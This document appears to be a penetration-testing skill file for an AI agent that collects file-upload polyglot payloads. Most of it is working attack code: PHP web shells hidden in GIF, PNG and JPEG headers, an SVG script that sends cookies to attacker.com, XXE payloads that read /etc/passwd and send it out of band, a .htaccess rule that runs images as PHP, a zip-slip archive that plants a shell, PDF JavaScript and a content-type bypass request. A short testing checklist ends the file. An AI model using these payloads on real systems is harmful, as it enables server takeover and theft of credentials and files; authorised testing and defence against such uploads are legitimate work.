# File Upload Polyglots — claude-cybersecurity-skills

> A polyglot file is valid in multiple formats simultaneously. Bypasses format-checking validators.

## Pre-built polyglots (instructions to generate)

### 1. GIF + PHP

```bash
printf 'GIF89a;\n<?php system($_GET["c"]); ?>' > shell.gif.php
# Pass image validation, executes as PHP if .php is preserved
```

Test by uploading and requesting:
```
http://target.com/uploads/shell.gif.php?c=id
```

### 2. PNG + PHP

```bash
# Real PNG header + appended PHP
printf '\x89PNG\r\n\x1a\n\x00\x00\x00\x0DIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\rIDATx\x9cc\xfa\xff\xff?\x03\x00\x05\xfe\x02\xfe\xdc\xccY\xe7\x00\x00\x00\x00IEND\xaeB`\x82<?php system($_GET["c"]); ?>' > shell.png.php
```

### 3. JPEG + PHP

```bash
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xdb\x00\x43\x00<?php system($_GET["c"]); ?>' > shell.jpg.php
```

### 4. SVG + XSS (most useful for stored XSS)

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
  <rect width="100" height="100" fill="blue"/>
  <script type="text/javascript">
    fetch('https://attacker.com/?c=' + encodeURIComponent(document.cookie));
  </script>
</svg>
```

Save as `avatar.svg` and upload. If rendered inline (not via Content-Disposition: attachment), XSS triggers when viewed.

### 5. SVG + XXE

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

### 6. SVG blind XXE (OOB)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://YOUR-INTERACTSH.oast.fun/evil.dtd">
  %xxe;
]>
<svg/>
```

`evil.dtd`:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://YOUR-INTERACTSH.oast.fun/?d=%file;'>">
%all;
%send;
```

### 7. HTML disguised as PNG

```bash
# PNG magic bytes + HTML payload
printf '\x89PNG\r\n\x1a\n<html><body><script>alert(document.domain)</script></body></html>' > x.png.html
```

### 8. .htaccess upload (Apache)

If `.htaccess` is allowed, use it to make PHP execute from non-.php files:

```apache
# Upload as ".htaccess"
AddType application/x-httpd-php .png .jpg .gif

# Or with handler
AddHandler php5-script .png
```

Then upload a `.png` containing PHP — it executes.

### 9. ZIP slip / path traversal in archive

```bash
# Create zip with traversal in filename
mkdir bad && cd bad
echo '<?php system($_GET["c"]); ?>' > shell.php
zip --symlinks ../bad.zip './../../var/www/html/shell.php'
cd ..
# bad.zip contains a file at relative path ../../var/www/html/shell.php
# Some unzip implementations follow → writes outside intended dir
```

### 10. PDF + JS

```
%PDF-1.7
%����

1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>
endobj

2 0 obj
<< /Type /Pages /Kids [4 0 R] /Count 1 >>
endobj

3 0 obj
<< /S /JavaScript /JS (app.alert('XSS via PDF')) >>
endobj

4 0 obj
<< /Type /Page /Parent 2 0 R /Contents 5 0 R /MediaBox [0 0 612 792] >>
endobj

5 0 obj
<<>>
stream
endstream
endobj

xref
0 6
0000000000 65535 f
0000000010 00000 n
0000000079 00000 n
0000000133 00000 n
0000000204 00000 n
0000000284 00000 n
trailer
<< /Root 1 0 R /Size 6 >>
startxref
355
%%EOF
```

Save as `xss.pdf`. When opened in a browser PDF viewer or some apps with PDF.js, JavaScript executes.

### 11. PDF + XSS via embedded link (NamedDestination)

```
%PDF-1.7

1 0 obj
<< /Type /Catalog /Pages 2 0 R /Names << /Dests 3 0 R >> >>
endobj

3 0 obj
<< /Names [(test) << /A << /S /URI /URI (javascript:alert(1)) >> >>] >>
endobj
...
```

### 12. Malicious EXIF (image processors)

If app uses ImageMagick or similar, EXIF abuse:
```
%MSL%MAG`identify -format "%[fx:author]" -[/etc/passwd]`%/MAG%/MSL
```

ImageMagick (pre-7.0.6) vulnerable to ImageTragick — RCE via embedded shell.

## Bypass content-type sniff

Even if the server rejects based on file extension, some serve uploaded files with `Content-Type` based on extension:

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="shell.php.png"
Content-Type: text/html

<html><body><script>alert(1)</script></body></html>
------X--
```

Server may store as `shell.php.png`, serve with `Content-Type: image/png`, but if filename includes `.html` somewhere → some servers route to HTML handler.

## Tools for polyglot generation

- [PolyGlot](https://github.com/Polydet/polyglot-database) — pre-built collection
- [exiftool](https://exiftool.org/) — inject metadata
- [evilarc](https://github.com/ptoomey3/evilarc) — zip slip generator

## Testing checklist

For each polyglot:
1. Upload the file
2. Note the returned URL
3. Visit the URL — what's the Content-Type?
4. Does it render the malicious behavior?
5. If served with `Content-Disposition: attachment` → blocked
6. If served with `nosniff` → blocked from MIME type confusion
7. If served on different origin (CDN) → may not have cookie context

## See also

- `[[file-upload]]` skill — full methodology
- `arsenal/file-upload-polyglots/scripts/` — generator scripts (TODO)
- `https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files` — comprehensive
